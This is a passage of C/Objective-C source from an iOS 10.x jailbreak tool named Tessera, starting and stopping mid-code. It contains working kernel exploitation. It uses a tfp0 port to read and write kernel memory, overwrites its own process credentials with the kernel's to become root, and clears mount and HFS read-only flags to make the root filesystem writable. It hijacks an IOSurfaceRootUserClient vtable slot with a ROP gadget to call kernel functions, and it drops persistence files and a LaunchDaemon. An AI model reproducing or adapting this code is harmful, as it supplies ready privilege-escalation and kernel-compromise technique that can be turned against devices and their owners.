        kvwrite32(tp, mp + 0x38, mf & ~0x4000u);              /* hide MNT_ROOTFS */
        kvwrite32(tp, mp + 0x3c, mk & ~0x08000000u);          /* clear TYPENAME_OVERRIDE */
    }
    errno = 0;
    int r = mount("hfs", "/", 0x10000u, &dev);
    int e = errno;
    uint32_t mf2 = 0;
    if (mp) { kvread32(tp, mp + 0x38, &mf2); kvread32(tp, mp + 0x3c, &mk2); }
    NSLog(@"TESSERA-SPMOUNT mount=%d errno=%d mflag=0x%08x mkern=0x%08x",
          r, e, (unsigned)mf2, (unsigned)mk2);
    if (mdata) { kvread32(tp, mdata, &hf); kvread32(tp, mdata + 0xb8, &atrb); }
    NSLog(@"TESSERA-SPMOUNT post hfs_flags=0x%08x vcbAtrb=0x%08x", (unsigned)hf, (unsigned)atrb);
    if (mp) { kvwrite32(tp, mp + 0x38, mf); kvwrite32(tp, mp + 0x3c, mk); }
    probe_path("sp-write-usr", "/usr/.tessera-w", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    return 0x71;
}

/* Credential walk only (sock_port), no mount writes */
__attribute__((visibility("default")))
int tessera_spcreds(void)
{
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    NSLog(@"TESSERA-SPCREDS tfp0=0x%x kbase=0x%x uid=%d pid=%d",
          (unsigned)tp, (unsigned)kb, getuid(), getpid());
    if (tp == MACH_PORT_NULL) return 0x80;
    init_kernel_memory(tp);
    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    NSLog(@"TESSERA-SPCREDS kernel_task=0x%x", (unsigned)ktask);
    uint32_t t = ktask;
    int mypid = getpid();
    for (int i = 0; i < 2000 && t; i++) {
        uint32_t next = 0, bsd = 0, pid = 0;
        if (kvread32(tp, t + 0x18, &next) != 0) break;
        if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
            kvread32(tp, bsd + 0x8, &pid) == 0 && pid == (uint32_t)mypid) {
            mytask = t; myproc = bsd;
            NSLog(@"TESSERA-SPCREDS found at iter=%d task=0x%x proc=0x%x", i, (unsigned)t, (unsigned)bsd);
            break;
        }
        t = next;
        if (t == ktask) break;
    }
    if (ktask) kvread32(tp, ktask + 0x22c, &kproc);
    if (kproc) kvread32(tp, kproc + 0x98, &kcred);
    NSLog(@"TESSERA-SPCREDS prog ktask=0x%x kproc=0x%x kcred=0x%x mytask=0x%x myproc=0x%x",
          (unsigned)ktask, (unsigned)kproc, (unsigned)kcred, (unsigned)mytask, (unsigned)myproc);
    if (mytask && myproc && kcred) {
        kvwrite32(tp, myproc + 0x98, kcred);
        setuid(0); setgid(0);
        NSLog(@"TESSERA-SPCREDS after uid=%d euid=%d", getuid(), geteuid());
    } else {
        NSLog(@"TESSERA-SPCREDS skip write (no validated proc)");
    }
    return 0x81;
}

/* Rootfs via data only: creds, find hfsmount, clear ro flags, probe write */
__attribute__((visibility("default")))
int tessera_sphfs(void)
{
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    if (tp == MACH_PORT_NULL) { NSLog(@"TESSERA-SPHFS no tfp0"); return 0x90; }
    init_kernel_memory(tp);
    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    uint32_t t = ktask; int mypid = getpid();
    for (int i = 0; i < 2000 && t; i++) {
        uint32_t next = 0, bsd = 0, pid = 0;
        if (kvread32(tp, t + 0x18, &next) != 0) break;
        if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
            kvread32(tp, bsd + 0x8, &pid) == 0 && pid == (uint32_t)mypid) { mytask = t; myproc = bsd; break; }
        t = next; if (t == ktask) break;
    }
    if (ktask) kvread32(tp, ktask + 0x22c, &kproc);
    if (kproc) kvread32(tp, kproc + 0x98, &kcred);
    if (myproc && kcred) { kvwrite32(tp, myproc + 0x98, kcred); setuid(0); setgid(0); }
    g_tfp0 = tp; g_my_ucred = kcred; g_kernproc = kproc;
    NSLog(@"TESSERA-SPHFS uid=%d pid=%d proc=0x%x", getuid(), mypid, (unsigned)myproc);

    uint32_t vn = 0, mp = 0, mf = 0, mk = 0;
    kvread32(tp, kva_of(kb, 0x80456138u), &vn);
    if (vn) kvread32(tp, vn + 0x84, &mp);
    if (mp) { kvread32(tp, mp + 0x38, &mf); kvread32(tp, mp + 0x3c, &mk); }
    NSLog(@"TESSERA-SPHFS mp=0x%x mflag=0x%08x mkern=0x%08x", (unsigned)mp, (unsigned)mf, (unsigned)mk);

    /* find mnt_data: a heap pointer in the mount struct that points back to mp */
    uint32_t hfs = 0, hoff = 0, backoff = 0;
    for (uint32_t off = 0x40; off < 0x400 && mp && !hfs; off += 4) {
        uint32_t p = 0;
        if (kvread32(tp, mp + off, &p) != 0 || p < 0x80000000u || p > 0xf0000000u) continue;
        for (uint32_t q = 0; q < 0x100; q += 4) {
            uint32_t w = 0;
            if (kvread32(tp, p + q, &w) == 0 && w == mp) { hfs = p; hoff = off; backoff = q; break; }
        }
    }
    uint32_t hf = 0, atrb = 0;
    if (hfs) { kvread32(tp, hfs, &hf); kvread32(tp, hfs + 0xb8, &atrb); }
    NSLog(@"TESSERA-SPHFS hfs=0x%x off=0x%x back=0x%x hfs_flags=0x%08x vcbAtrb=0x%08x",
          (unsigned)hfs, (unsigned)hoff, (unsigned)backoff, (unsigned)hf, (unsigned)atrb);

    if (mp) { kvwrite32(tp, mp + 0x38, mf & ~1u); kvwrite32(tp, mp + 0x3c, mk & ~0x08000000u); }
    if (hfs) kvwrite32(tp, hfs, hf & ~1u);          /* clear HFS_READ_ONLY */
    uint32_t mf2 = 0;
    if (mp) kvread32(tp, mp + 0x38, &mf2);
    NSLog(@"TESSERA-SPHFS after mflag=0x%08x", (unsigned)mf2);
    probe_path("sphfs-write", "/usr/.tessera-w", O_CREAT | O_WRONLY | O_TRUNC, 0644);
    return 0x91;
}

/* Stock stage 1 on sock_port: root -> rootfs writable (mount data flags)
   -> extract procyon -> reboot.  No v0rtex, no mount(2). */
/* ---- Tessera phased install --------------------------------------------
   Phase 1 (rootfs half survives?): extract everything except procyon's
   SpringBoard-disable plist.  Nothing here can take the UI down, so the
   next boot either shows the untether working (loader symlink is live) or
   a normal phone.
   Phase 2: the rootfs half is still present after a boot, so arm the
   untether (plist) and drop a rescue daemon that brings SpringBoard back
   if the boot chain does not finish.                                        */

static void tf_put(int fd, const char *p, size_t n)
{
    size_t off = 0;
    while (off < n) { ssize_t w = write(fd, p + off, n - off); if (w <= 0) break; off += (size_t)w; }
}

static void tf_write(char *path, const char *body, int len, int mode)
{
    int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, mode);
    if (fd < 0) { NSLog(@"TESSERA-WRITE open %s: %d", path, errno); return; }
    tf_put(fd, body, (size_t)len);
    if (fsync(fd) != 0) NSLog(@"TESSERA-WRITE fsync %s: %d", path, errno);
    fchmod(fd, mode);
    close(fd);
    NSLog(@"TESSERA-WRITE %s len=%d", path, len);
}

static void tf_mlog(const char *line)
{
    int fd = open("/var/mobile/Media/tessera.log", O_CREAT | O_WRONLY | O_APPEND, 0644);
    if (fd < 0) return;
    tf_put(fd, line, strlen(line));
    tf_put(fd, "\n", 1);
    fsync(fd);
    close(fd);
}

static mach_port_t tf_root(uint32_t *kb_out, uint32_t *mp_out)
{
    kptr_t kb = 0;
    mach_port_t tp = sock_port_get_tfp0(&kb);
    if (tp == MACH_PORT_NULL) return MACH_PORT_NULL;
    init_kernel_memory(tp);
    uint32_t ktask = 0, mytask = 0, myproc = 0, kproc = 0, kcred = 0;
    kvread32(tp, kva_of(kb, 0x80456030u), &ktask);
    uint32_t t = ktask; int mypid = getpid();
    for (int i = 0; i < 2000 && t; i++) {
        uint32_t next = 0, bsd = 0, pid = 0;
        if (kvread32(tp, t + 0x18, &next) != 0) break;
        if (kvread32(tp, t + 0x22c, &bsd) == 0 && bsd &&
            kvread32(tp, bsd + 0x8, &pid) == 0 && pid == (uint32_t)mypid) { mytask = t; myproc = bsd; break; }
        t = next; if (t == ktask) break;
    }
    if (ktask) kvread32(tp, ktask + 0x22c, &kproc);
    if (kproc) kvread32(tp, kproc + 0x98, &kcred);
    if (myproc && kcred) { kvwrite32(tp, myproc + 0x98, kcred); setuid(0); setgid(0); }
    g_tfp0 = tp; g_my_ucred = kcred; g_kernproc = kproc;
    uint32_t vn = 0, mp = 0, mf = 0, mk = 0;
    kvread32(tp, kva_of(kb, 0x80456138u), &vn);
    if (vn) kvread32(tp, vn + 0x84, &mp);
    if (mp) { kvread32(tp, mp + 0x38, &mf); kvread32(tp, mp + 0x3c, &mk); }
    if (mp) { kvwrite32(tp, mp + 0x38, mf & ~1u); kvwrite32(tp, mp + 0x3c, mk & ~0x08000000u); }
    if (kb_out) *kb_out = (uint32_t)kb;
    if (mp_out) *mp_out = mp;
    return tp;
}

static const char *tf_rescue_sh =
"#!/bin/sh\n"
"exec >>/var/mobile/Media/tessera-boot.log 2>&1\n"
"echo \"=== tessera rescue boot\"\n"
"/bin/date\n"
"/bin/ls -l /usr/libexec/wifiFirmwareLoaderLegacy /usr/sbin/racoon /etc/racoon/racoon.conf /etc/racoon/stage2 /var/root/procyon/stage3.bin /usr/bin/procyon\n"
"/bin/cat /var/db/com.apple.xpc.launchd/disabled.plist\n"
"/bin/launchctl list | /usr/bin/grep -iE 'racoon|firmware|SpringBoard|backboard'\n"
"/bin/sleep 20\n"
"/bin/launchctl enable system/com.apple.backboardd\n"
"/bin/launchctl enable system/com.apple.SpringBoard\n"
"/bin/launchctl start system/com.apple.backboardd\n"
"/bin/launchctl start system/com.apple.SpringBoard\n"
"echo \"=== tessera rescue done\"\n";

static const char *tf_rescue_plist =
"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
"<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
"<plist version=\"1.0\">\n<dict>\n"
"<key>Label</key><string>com.tessera.rescue</string>\n"
"<key>ProgramArguments</key><array><string>/bin/sh</string><string>/var/root/tessera-rescue.sh</string></array>\n"
"<key>RunAtLoad</key><true/>\n"
"<key>KeepAlive</key><false/>\n"
"</dict>\n</plist>\n";

/* ---------------- kexec via a real IOSurfaceRootUserClient ----------------
   sockH3lix kutil.m ported to the sock_port tfp0 flow (32-bit).  We keep the
   real connection port and only swap its ip_kobject to a copy of the user
   client whose vtable is a copy with slot 0xE1 (IOUserClient::
   getExternalTrapForIndex) redirected to `ldr r0,[r0,#0xc]; bx lr`
   (static 0x802D1D45).  The trap then returns *(fake+0xC) = fake+0x100 as the
   IOExternalTrap*, which is why the {object, func, adjust} triple lives there.
   Every call must stay inside this process while the connection is open. */
#define KX_SLOT_TRAP   0xE1u        /* vtable slot, offset 0x384 */
#define KX_GADGET_LDR  0x2d0d45u    /* 0x802D1D45: ldr r0,[r0,#0xc]; bx lr */
#define KX_IP_KOBJECT  0x48u        /* kport_t.ip_kobject, 10.x 32-bit */

static mach_port_t g_kx_uc;
static uint32_t g_kx_port_kaddr, g_kx_real_obj, g_kx_fake_obj, g_kx_fake_vtab;
static int g_kx_state;              /* 1 = ready */

static int kx_init(mach_port_t tp, uint32_t kb)
{
    char l[220];
    uint32_t kslide = kslide_of(kb);
    mach_port_t svc = IOServiceGetMatchingService(kIOMasterPortDefault,
                                                  IOServiceMatching("IOSurfaceRoot"));
    if (!svc) { tf_mlog("kx: no IOSurfaceRoot"); return -1; }
    mach_port_t uc = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &uc);
    (void)IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        snprintf(l, sizeof l, "kx: IOServiceOpen kr=0x%x", kr); tf_mlog(l);
        return -2;
    }
    uint32_t portk = (uint32_t)find_port(uc, task_self_addr());
    uint32_t obj = 0, vt = 0;
    if (portk >= 0x80000000u) obj = (uint32_t)kread_uintptr(portk + KX_IP_KOBJECT);
    if (obj >= 0x80000000u) vt = (uint32_t)kread_uintptr(obj);
    snprintf(l, sizeof l, "kx: uc=0x%x port=0x%x obj=0x%x vt=0x%x", uc, portk, obj, vt);
    tf_mlog(l);
    if (vt < 0x80000000u) return -3;

    uint32_t slot = (uint32_t)kread_uintptr(vt + KX_SLOT_TRAP * 4);
    uint32_t probe = (slot >= 0x80000000u) ? (uint32_t)kread_uintptr(slot & ~1u) : 0;
    snprintf(l, sizeof l, "kx: slot=0x%x probe=0x%08x", slot, probe);
    tf_mlog(l);
    if (probe != 0x47702000u) {          /* movs r0,#0 ; bx lr */
        tf_mlog("kx: slot guard failed, not getExternalTrapForIndex");
        return -4;
    }

    void *buf = malloc(0x1000);
    uint32_t vtab = (uint32_t)kmem_alloc(0x1000);
    uint32_t fake = (uint32_t)kmem_alloc(0x1000);
    if (!buf || !vtab || !fake) { if (buf) free(buf); tf_mlog("kx: alloc failed"); return -5; }
    if (kread(vt, buf, 0x1000) != 0x1000) { free(buf); tf_mlog("kx: vtab read short"); return -6; }
    if (kwrite(vtab, buf, 0x1000) != 0x1000) { free(buf); tf_mlog("kx: vtab write short"); return -7; }
    memset(buf, 0, 0x1000);
    if (kread(obj, buf, 0x5c) != 0x5c) { free(buf); tf_mlog("kx: client read short"); return -8; }
    if (kwrite(fake, buf, 0x5c) != 0x5c) { free(buf); tf_mlog("kx: client write short"); return -9; }
    free(buf);

    kwrite_uintptr(vtab + KX_SLOT_TRAP * 4, (uintptr_t)(kslide + KX_GADGET_LDR));
    kwrite_uintptr(fake, vtab);                 /* vtable */
    kwrite_uint32(fake + 0x04, 100);            /* OSObject retain count */
    kwrite_uintptr(fake + 0x0c, fake + 0x100);  /* trap pointer */
    kwrite_uint32(fake + 0x5c, 100);            /* IOUserClient __ipc */
    kwrite_uintptr(portk + KX_IP_KOBJECT, fake);
    g_kx_uc = uc; g_kx_port_kaddr = portk; g_kx_real_obj = obj;
    g_kx_fake_obj = fake; g_kx_fake_vtab = vtab; g_kx_state = 1;
    tf_mlog("kx: ready");
    return 0;
}

static uint32_t kx_call(uint32_t fn, uint32_t x0, uint32_t x1, uint32_t x2,
                        uint32_t x3, uint32_t x4, uint32_t x5, uint32_t x6)
{
    if (g_kx_state != 1) return 0xffffffffu;
    kwrite_uint32(g_kx_fake_obj + 0x100, x0);
    kwrite_uint32(g_kx_fake_obj + 0x104, fn);
    kwrite_uint32(g_kx_fake_obj + 0x108, 0);
    return (uint32_t)IOConnectTrap6(g_kx_uc, 0, x1, x2, x3, x4, x5, x6);
}

static void kx_term(void)
{
    if (g_kx_state == 1 && g_kx_port_kaddr)
        kwrite_uintptr(g_kx_port_kaddr + KX_IP_KOBJECT, g_kx_real_obj);
    g_kx_state = 0;
    /* the fake vtable/client allocations are intentionally leaked: these are
       memory-object mappings and mach_vm_deallocate on them asserts in VM */
}

static void vh_disk_log(const char *tag)
{
    unsigned char vh[512];
    char l[240];
    memset(vh, 0, sizeof vh);
    errno = 0;
    int fd = open("/dev/disk0s1s1", O_RDONLY);
    if (fd < 0) {
        snprintf(l, sizeof l, "vh %s: open errno=%d", tag, errno);
        tf_mlog(l);
        return;
    }
    errno = 0;
    ssize_t r = pread(fd, vh, 512, 1024);
    int e = errno;
    unsigned char v0[16];
    memset(v0, 0, sizeof v0);
    errno = 0;
    ssize_t r0 = pread(fd, v0, 16, 0);
    int e0 = errno;
    close(fd);
    uint32_t atrb = ((uint32_t)vh[4] << 24) | ((uint32_t)vh[5] << 16) |
                    ((uint32_t)vh[6] << 8) | (uint32_t)vh[7];
    snprintf(l, sizeof l,
             "vh %s: r=%d e=%d b=%02x%02x%02x%02x%02x%02x%02x%02x sig=%02x%02x atrb=0x%08x",
             tag, (int)r, e, vh[0], vh[1], vh[2], vh[3], vh[4], vh[5], vh[6], vh[7],
             vh[0], vh[1], atrb);
    tf_mlog(l);
    snprintf(l, sizeof l, "vh %s@0: r=%d e=%d b=%02x%02x%02x%02x%02x%02x%02x%02x",
             tag, (int)r0, e0, v0[0], v0[1], v0[2], v0[3], v0[4], v0[5], v0[6], v0[7]);
    tf_mlog(l);
}

__attribute__((visibility("default")))
int tessera_run(unsigned char *data, unsigned len)
{
    int pr_unused = 0; (void)pr_unused;
    /* logged before tf_root(): a failed groom must still leave a trace */
    tf_mlog("entry-enter");
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    tf_mlog("root-done");
    NSLog(@"TESSERA-RUN start tfp0=0x%x kbase=0x%x len=%u uid=%d", (unsigned)tp, kb, len, getuid());
    if (tp == MACH_PORT_NULL) { NSLog(@"TESSERA-RUN no tfp0"); return -1; }

    uint32_t enf = 0xffffffffu, mf2 = 0;
    kvread32(tp, kva_of(kb, 0x803fe20cu), &enf);
    if (mp) kvread32(tp, mp + 0x38, &mf2);

    char tgt[256]; tgt[0] = 0;
    ssize_t rl = readlink("/usr/libexec/wifiFirmwareLoaderLegacy", tgt, sizeof tgt - 1);
    if (rl > 0) tgt[rl] = 0;
    int have = (access("/usr/bin/procyon", F_OK) == 0 &&
                access("/var/root/procyon/stage3.bin", F_OK) == 0);
    int loader_ok = (rl > 0 && strcmp(tgt, "/usr/sbin/racoon") == 0);
    NSLog(@"TESSERA-RUN enforce=0x%x mflag=0x%08x procyon=%d loader=%d ->%s uid=%d",
          (unsigned)enf, (unsigned)mf2, have, loader_ok, tgt, getuid());
    char line[320];
    snprintf(line, sizeof line, "run enforce=0x%x mflag=0x%08x procyon=%d loader=%d mark=%d ->%s",
             (unsigned)enf, (unsigned)mf2, have, loader_ok, access("/usr/.tessera-persist", F_OK), tgt);
    tf_mlog(line);

    if (!TESSERA_ONE_FILE && (!g_data || g_len < 8)) { NSLog(@"TESSERA-RUN no payload"); return -3; }

    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char dir[512];
    snprintf(dir, sizeof dir, "%stessera", tmp);
    mkdir(dir, 0755);
    char procyon_path[640] = {0};
    size_t off = 0;
    while (off + 4 <= g_len) {
        uint32_t nl = le32(g_data + off); off += 4;
        if (off + nl + 4 > g_len || nl == 0 || nl > 200) break;
        char name[201]; memcpy(name, g_data + off, nl); name[nl] = 0; off += nl;
        uint32_t dl = le32(g_data + off); off += 4;
        if (off + dl > g_len) break;
        const unsigned char *body = g_data + off; off += dl;
        const char *sha = sha_for(name, nl);
        if (!sha || !sha256_ok(body, dl, sha)) { NSLog(@"TESSERA-RUN skip %s", name); continue; }
        if (strcmp(name, PROCYON_NAME) == 0) {
            snprintf(procyon_path, sizeof procyon_path, "%s/%s", dir, name);
            NSLog(@"TESSERA-RUN tar n=%u r=%d", dl, write_all(procyon_path, body, dl));
        }
    }
    if (!TESSERA_ONE_FILE && !procyon_path[0]) {
        NSLog(@"TESSERA-RUN no procyon tar");
        tf_mlog("no payload; reboot");
        sync(); sleep(2); reboot(0);
        while (1) sleep(1);
        return -4;
    }

    if (enf == 0 && have) {
        NSLog(@"TESSERA-RUN UNTETHER-ACTIVE (enforce=0)");
        tf_mlog("untether active: enforce=0");
        sync(); sleep(2); reboot(0);
        while (1) sleep(1);
        return 0;
    }



    (void)pr_unused;
    /* First the real upgrade: clear MNT_ROOTFS (skips the compile-time
       SECURE_KERNEL rw check without a text patch), then mount(MNT_UPDATE)
       with the kernel 0x28-byte hfs_mount_args.  mount_common reopens the
       device FREAD|FWRITE and HFS restarts the journal and clears
       vcbAtrb & 0x100, which is what makes writes durable. */
    {
        uint32_t mf0 = 0, mk0 = 0;
        if (mp) kvread32(tp, mp + 0x38, &mf0);
        if (mp) kvread32(tp, mp + 0x3c, &mk0);
        /* Keep MNT_RDONLY: mount_common only performs the rw upgrade (and the
           d_open(FREAD|FWRITE)) when the mount is still read-only and it can
           set MNTK_WANTRDWR.  Clear only MNT_ROOTFS (SECURE_KERNEL gate) and
           MNTK_TYPENAME_OVERRIDE (else EPERM). */
        if (mp) kvwrite32(tp, mp + 0x38, mf0 & ~0x4000u);
        if (mp) kvwrite32(tp, mp + 0x3c, mk0 & ~0x800u);
        /* data == NULL first (HFS skips the copyin); then the struct with an
           inline fspec, on the stack so its mapping never depends on image
           padding. */
        /* mount_common: copyin first word as char *devpath, namei() it, then
           pass everything after it to VFS_MOUNT as the fs args.  Use a large
           buffer and an image-resident path so neither copyin can run off the
           end of a stack frame. */
        char fst[4]; fst[0] = 'h'; fst[1] = 'f'; fst[2] = 's'; fst[3] = 0;
        char pp[2];  pp[0] = '/'; pp[1] = 0;
        static char devstr[] = "/dev/disk0s1s1";
        static char big[0x1000];
        memset(big, 0, sizeof big);
        *(char **)big = devstr;                 /* devpath, then zeroed args */
        errno = 0;
        int mr = mount(fst, pp, MNT_UPDATE, big);
        int me = errno;
        { char m0[140]; snprintf(m0, sizeof m0, "up1: A(devptr+args) r=%d errno=%d", mr, me); tf_mlog(m0); }
        if (mr != 0) {
            errno = 0;
            int mr2 = mount(fst, pp, MNT_UPDATE, devstr);   /* string as data */
            int me2 = errno;
            char m1[140]; snprintf(m1, sizeof m1, "up1: B(string) r=%d errno=%d", mr2, me2); tf_mlog(m1);
            if (mr2 == 0) { mr = 0; me = 0; }
        }        { char m0[120]; snprintf(m0, sizeof m0, "up1: mount(null) r=%d errno=%d", mr, me); tf_mlog(m0); }
        if (mr != 0) tf_mlog("up1: mount failed");
        uint32_t mf1 = 0, mk1 = 0;
        if (mp) { kvread32(tp, mp + 0x38, &mf1); kvread32(tp, mp + 0x3c, &mk1); }
        char mu[180];
        snprintf(mu, sizeof mu, "up1: mount r=%d errno=%d mf=0x%08x mk=0x%08x", mr, me,
                 (unsigned)mf1, (unsigned)mk1);
        tf_mlog(mu);
    }

    /* Manual upgrade, offsets straight from hfsmount (hfs.h):
         hfs_flags   0x00  bit0 HFS_READ_ONLY, 0x80000 HFS_RDONLY_DOWNGRADE
         hfs_mp      0x30  -> struct mount (validation)
         vcbAtrb     0xb8  bit 0x100 kHFSVolumeUnmountedMask
       The unmounted bit is why writes are thrown away at boot: the volume is
       never marked clean, so the journal is not replayed. */
    {
        uint32_t hfsmp2 = 0, fl = 0, atrb = 0, hmp = 0;
        if (mp) kvread32(tp, mp + 0x8b4, &hfsmp2);
        if (hfsmp2 >= 0x80000000u) {
            kvread32(tp, hfsmp2 + 0x30, &hmp);
            if (hmp != mp) hfsmp2 = 0;
        }
        if (hfsmp2) {
            kvread32(tp, hfsmp2, &fl);
            /* Diagnostic: is +0xb4 a live field (write sticks) or a copy
               (write re-appears), and is the page writable at all? */
            {
                uint32_t p0 = 0, p4 = 0, p8 = 0, pc = 0;
                kvread32(tp, hfsmp2 + 0xb0, &p0);
                kvread32(tp, hfsmp2 + 0xb4, &p4);
                kvread32(tp, hfsmp2 + 0xb8, &p8);
                kvread32(tp, hfsmp2 + 0xbc, &pc);
                char bl[200];
                snprintf(bl, sizeof bl, "diag PRE  b0=%08x b4=%08x b8=%08x bc=%08x",
                         (unsigned)p0, (unsigned)p4, (unsigned)p8, (unsigned)pc);
                tf_mlog(bl);
                kvwrite32(tp, hfsmp2 + 0xb4, 0x00002000u);
                uint32_t r4 = 0;
                kvread32(tp, hfsmp2 + 0xb4, &r4);
                kvwrite32(tp, hfsmp2 + 0xb8, 0xdeadbeefu);
                uint32_t r8 = 0;
                kvread32(tp, hfsmp2 + 0xb8, &r8);
                kvwrite32(tp, hfsmp2 + 0xb8, p8);   /* restore */
                uint32_t r4b = 0;
                kvread32(tp, hfsmp2 + 0xb4, &r4b);
                snprintf(bl, sizeof bl, "diag W b4->%08x b8->%08x b4again=%08x",
                         (unsigned)r4, (unsigned)r8, (unsigned)r4b);
                tf_mlog(bl);
            }
            /* one-shot struct dump for offline analysis (read-only) */
            {
                char dl[200];
                snprintf(dl, sizeof dl, "DUMP hfsmp=0x%x mp=0x%x", hfsmp2, mp);
                tf_mlog(dl);
                for (uint32_t o = 0; o < 0x300; o += 16) {
                    char line[200]; int n = 0;
                    n += snprintf(line + n, sizeof line - n, "D%03x:", o);
                    for (uint32_t k = 0; k < 16; k += 4) {
                        uint32_t v = 0;
                        kvread32(tp, hfsmp2 + o + k, &v);
                        n += snprintf(line + n, sizeof line - n, " %08x", v);
                    }
                    tf_mlog(line);
                }
                tf_mlog("DUMP end");
            }
            char vl[200];
            /* Read the on-disk volume header to learn the real attribute
               value, then find the same word inside the hfsmount.  That
               locates vcbAtrb without guessing an offset. */
            unsigned char vh[512];
            uint32_t atrb_disk = 0;
            int dfd = open("/dev/disk0s1s1", O_RDONLY);
            if (dfd >= 0) {
                if (pread(dfd, vh, 512, 1024) == 512) {
                    atrb_disk = (uint32_t)vh[4] | ((uint32_t)vh[5] << 8) |
                                ((uint32_t)vh[6] << 16) | ((uint32_t)vh[7] << 24);
                }
                close(dfd);
            }
            snprintf(vl, sizeof vl, "hfs: disk atrb=0x%08x sig=%02x%02x", (unsigned)atrb_disk, vh[0], vh[1]);
            tf_mlog(vl);
            uint32_t at_off = 0, at_val = 0;
            for (uint32_t off = 0x08; off < 0x400; off += 4) {
                uint32_t v = 0;
                if (kvread32(tp, hfsmp2 + off, &v) != 0) continue;
                if (atrb_disk && (v == atrb_disk || v == (atrb_disk & ~0x100u))) {
                    if (!at_off) { at_off = off; at_val = v; }
                    snprintf(vl, sizeof vl, "hfs: atrb match@0x%x=0x%08x", off, v);
                    tf_mlog(vl);
                }
            }
            if (!at_off) { at_off = 0xb4; at_val = 0; kvread32(tp, hfsmp2 + 0xb4, &at_val); }
            if (at_off) {
                /* clear every lock/clean bit: software lock 0x8000, unmounted
                   0x100, hardware lock 0x1 - the volume must not be locked or
                   HFS treats it as read-only even with MNT_RDONLY cleared. */
                kvwrite32(tp, hfsmp2 + at_off, at_val & ~(0x8000u | 0x100u | 0x1u));
                uint32_t nv = 0;
                kvread32(tp, hfsmp2 + at_off, &nv);
                snprintf(vl, sizeof vl, "hfs: atrb@0x%x -> 0x%08x", at_off, nv);
                tf_mlog(vl);
            } else {
                tf_mlog("hfs: no attribute word found");
            }
            kvwrite32(tp, hfsmp2, fl & ~(1u | 0x80000u));
            /* hfs_header_dirty (0xb2) / minor_change (0xb3): make HFS flush the
               volume header, including the clean bit, on the next sync. */
            {
                uint32_t hd = 0;
                kvread32(tp, hfsmp2 + 0xb0, &hd);
                hd |= 0x00010100u;                 /* bytes b2 and b3 */
                kvwrite32(tp, hfsmp2 + 0xb0, hd);
            }
            uint32_t fl2 = 0;
            kvread32(tp, hfsmp2, &fl2);
            snprintf(vl, sizeof vl, "hfs: flags 0x%x -> 0x%x", fl, fl2);
            tf_mlog(vl);
        } else {
            tf_mlog("hfs: hfsmount not found");
        }
    }

    /* Fallback: HFS's own flag, in case the VFS update was refused. */
    /* No mount(2) call at all: HFS's update path reads `data` as a struct and
       is fragile, and the gate that actually blocks writes is not the VFS flag
       but HFS's own HFS_READ_ONLY.  struct mount.mnt_data is at 0x8b8
       (mnt_vfsstat is 0x868 bytes and sits after mnt_maxsymlinklen at 0x48),
       and struct hfsmount starts with hfs_flags; bit 0 is HFS_READ_ONLY. */
    {
        uint32_t mf0 = 0;
        if (mp) kvread32(tp, mp + 0x38, &mf0);
        if (mp) kvwrite32(tp, mp + 0x38, mf0 & ~1u);          /* ~MNT_RDONLY */
        { char l0[96]; snprintf(l0, sizeof l0, "mnt_flag 0x%08x -> rw", (unsigned)mf0); tf_mlog(l0); }

        uint32_t hfsmp = 0;
        uint32_t cand = 0;
        if (mp) kvread32(tp, mp + 0x8b4, &cand);   /* struct mount.mnt_data */
        if (cand >= 0x80000000u) {
            uint32_t hmp = 0;
            kvread32(tp, cand + 0x30, &hmp);       /* hfsmount.hfs_mp */
            if (hmp != mp) {
                char lb[96];
                snprintf(lb, sizeof lb, "mnt_data=0x%x hfs_mp=0x%x mismatch", cand, hmp);
                tf_mlog(lb);
                cand = 0;
            }
        }
        for (uint32_t off = 0x700; off <= 0xa00 && mp && !cand; off += 4) {
            uint32_t p = 0;
            if (kvread32(tp, mp + off, &p) != 0 || p < 0x80000000u) continue;
            uint32_t blk = 0, fl = 0, cnt = 0;
            if (kvread32(tp, p, &fl) != 0) continue;
            kvread32(tp, p + 4, &blk);
            kvread32(tp, p + 8, &cnt);
            if ((blk == 0x200 || blk == 0x400 || blk == 0x800 || blk == 0x1000) && cnt > 1000) {
                hfsmp = p;
                { char l1[128]; snprintf(l1, sizeof l1, "hfsmp@0x%x=0x%x flags=0x%x", off, p, fl); tf_mlog(l1); }
                break;
            }
        }
        if (!hfsmp && cand >= 0x80000000u) {
            uint32_t blk = 0, cnt = 0;
            kvread32(tp, cand + 4, &blk);
            kvread32(tp, cand + 8, &cnt);
            { char l2[128]; snprintf(l2, sizeof l2, "mnt_data=0x%x blk=0x%x cnt=%u", cand, blk, cnt); tf_mlog(l2); }
            if ((blk == 0x200 || blk == 0x400 || blk == 0x800 || blk == 0x1000)) hfsmp = cand;
        }
        if (hfsmp) {
            uint32_t fl = 0;
            kvread32(tp, hfsmp, &fl);
            { char l3[96]; snprintf(l3, sizeof l3, "hfs_flags=0x%x", fl); tf_mlog(l3); }
            if (fl & 1u) {
                kvwrite32(tp, hfsmp, fl & ~1u);
                uint32_t nf = 0;
                kvread32(tp, hfsmp, &nf);
                { char l4[96]; snprintf(l4, sizeof l4, "hfs: HFS_READ_ONLY cleared -> 0x%x", nf); tf_mlog(l4); }
            }
        } else {
            tf_mlog("hfs: hfsmount not found");
        }
    }

    /* ---- persistence: set hfs_header_dirty, then let sync() flush ----
       Verified against the 10.3.3 kernelcache + hfs-366.70.1:
         hfsmount+0xB2 hfs_header_dirty        hfsmount+0xB3 minor_change
